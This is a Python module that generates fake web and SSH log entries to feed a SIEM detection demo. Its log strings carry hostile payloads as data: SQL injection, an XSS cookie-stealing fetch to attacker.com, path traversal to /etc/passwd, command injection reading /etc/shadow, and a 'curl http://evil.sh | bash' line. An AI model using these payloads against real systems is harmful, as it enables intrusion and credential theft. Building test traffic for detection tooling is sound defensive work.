"""
Autonomous Live Cyber Attack Traffic Simulator
Generates realistic multi-vector attack events for real-time demo & portfolio presentation.
"""
import asyncio
import random
from datetime import datetime
from app.services.siem_orchestrator import process_log_entry

SIMULATOR_RUNNING = True

ATTACK_SCENARIOS = [
    # SQL Injections
    lambda ip: f'{ip} - - [{datetime.utcnow().strftime("%d/%b/%Y:%H:%M:%S +0000")}] "GET /api/v1/users?id=1%20UNION%20SELECT%20null,username,password_hash%20FROM%20admin_users-- HTTP/1.1" 200 4120 "https://google.com" "sqlmap/1.7.2#stable"',
    lambda ip: f'{ip} - - [{datetime.utcnow().strftime("%d/%b/%Y:%H:%M:%S +0000")}] "POST /login.php HTTP/1.1" 500 1204 "http://target.com/login" "Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/120.0.0.0"',
    lambda ip: f'{ip} - - [{datetime.utcnow().strftime("%d/%b/%Y:%H:%M:%S +0000")}] "GET /products.php?category=\' OR 1=1; WAITFOR DELAY \'0:0:5\'-- HTTP/1.1" 200 8920 "http://target.com" "Mozilla/5.0"',

    # XSS Payloads
    lambda ip: f'{ip} - - [{datetime.utcnow().strftime("%d/%b/%Y:%H:%M:%S +0000")}] "GET /search?q=<script>fetch(\'http://attacker.com/steal?c=\'+document.cookie)</script> HTTP/1.1" 200 3120 "http://target.com" "Mozilla/5.0"',
    lambda ip: f'{ip} - - [{datetime.utcnow().strftime("%d/%b/%Y:%H:%M:%S +0000")}] "POST /comments.php?name=<svg/onload=alert(document.domain)> HTTP/1.1" 201 540 "http://target.com/blog" "Mozilla/5.0"',

    # Path Traversal
    lambda ip: f'{ip} - - [{datetime.utcnow().strftime("%d/%b/%Y:%H:%M:%S +0000")}] "GET /download.php?file=../../../../etc/passwd HTTP/1.1" 200 1850 "http://target.com" "Nikto/2.1.6"',
    lambda ip: f'{ip} - - [{datetime.utcnow().strftime("%d/%b/%Y:%H:%M:%S +0000")}] "GET /static/..%2f..%2f..%2fwindows/win.ini HTTP/1.1" 404 140 "http://target.com" "curl/8.4.0"',

    # Command Injection
    lambda ip: f'{ip} - - [{datetime.utcnow().strftime("%d/%b/%Y:%H:%M:%S +0000")}] "GET /ping.cgi?host=127.0.0.1;cat%20/etc/shadow HTTP/1.1" 500 240 "http://target.com" "Mozilla/5.0"',
    lambda ip: f'{ip} - - [{datetime.utcnow().strftime("%d/%b/%Y:%H:%M:%S +0000")}] "POST /run.php?cmd=curl%20http://evil.sh%20|%20bash HTTP/1.1" 200 450 "http://target.com" "python-requests/2.31.0"',

    # Sensitive File Probing
    lambda ip: f'{ip} - - [{datetime.utcnow().strftime("%d/%b/%Y:%H:%M:%S +0000")}] "GET /.env HTTP/1.1" 200 480 "-" "Go-http-client/1.1"',
    lambda ip: f'{ip} - - [{datetime.utcnow().strftime("%d/%b/%Y:%H:%M:%S +0000")}] "GET /.git/HEAD HTTP/1.1" 200 23 "-" "masscan/1.3.2"',

    # Benign Traffic
    lambda ip: f'{ip} - - [{datetime.utcnow().strftime("%d/%b/%Y:%H:%M:%S +0000")}] "GET /dashboard HTTP/1.1" 200 6210 "http://target.com" "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7)"',
    lambda ip: f'{ip} - - [{datetime.utcnow().strftime("%d/%b/%Y:%H:%M:%S +0000")}] "GET /assets/app.js HTTP/1.1" 304 0 "http://target.com/dashboard" "Mozilla/5.0 (Windows NT 10.0)"',
    lambda ip: f'{ip} - - [{datetime.utcnow().strftime("%d/%b/%Y:%H:%M:%S +0000")}] "GET /api/v1/health HTTP/1.1" 200 45 "-" "UptimeRobot/2.0"',
]

ATTACKER_IPS = [
    "185.220.101.5",    # Russia / Tor exit
    "103.251.167.20",   # China
    "45.154.255.89",    # Germany
    "91.240.118.150",   # Netherlands
    "177.54.148.12",    # Brazil
    "14.139.241.10",    # India
    "194.26.29.112",    # United States
    "175.45.176.10",    # North Korea
    "185.190.140.22",   # Iran
    "192.168.1.105"     # Internal LAN
]

SSH_USERS = ["root", "admin", "ubuntu", "postgres", "guest", "test", "deploy"]

async def run_simulation_loop():
    global SIMULATOR_RUNNING
    # Pre-seed with some initial logs on startup
    for _ in range(5):
        ip = random.choice(ATTACKER_IPS)
        scenario = random.choice(ATTACK_SCENARIOS)
        await process_log_entry(scenario(ip), "nginx")

    while True:
        if SIMULATOR_RUNNING:
            ip = random.choice(ATTACKER_IPS)
            roll = random.random()

            if roll < 0.35:
                # SSH Brute force burst
                user = random.choice(SSH_USERS)
                auth_line = f'{datetime.utcnow().strftime("%b %d %H:%M:%S")} secure-node-01 sshd[{random.randint(10000, 99999)}]: Failed password for invalid user {user} from {ip} port {random.randint(30000, 60000)} ssh2'
                await process_log_entry(auth_line, "auth")

            else:
                # Web attack or benign log
                scenario = random.choice(ATTACK_SCENARIOS)
                await process_log_entry(scenario(ip), "nginx")

        # Sleep between 1.5 to 3.5 seconds
        await asyncio.sleep(random.uniform(1.5, 3.5))

def toggle_simulator(enabled: bool) -> bool:
    global SIMULATOR_RUNNING
    SIMULATOR_RUNNING = enabled
    return SIMULATOR_RUNNING
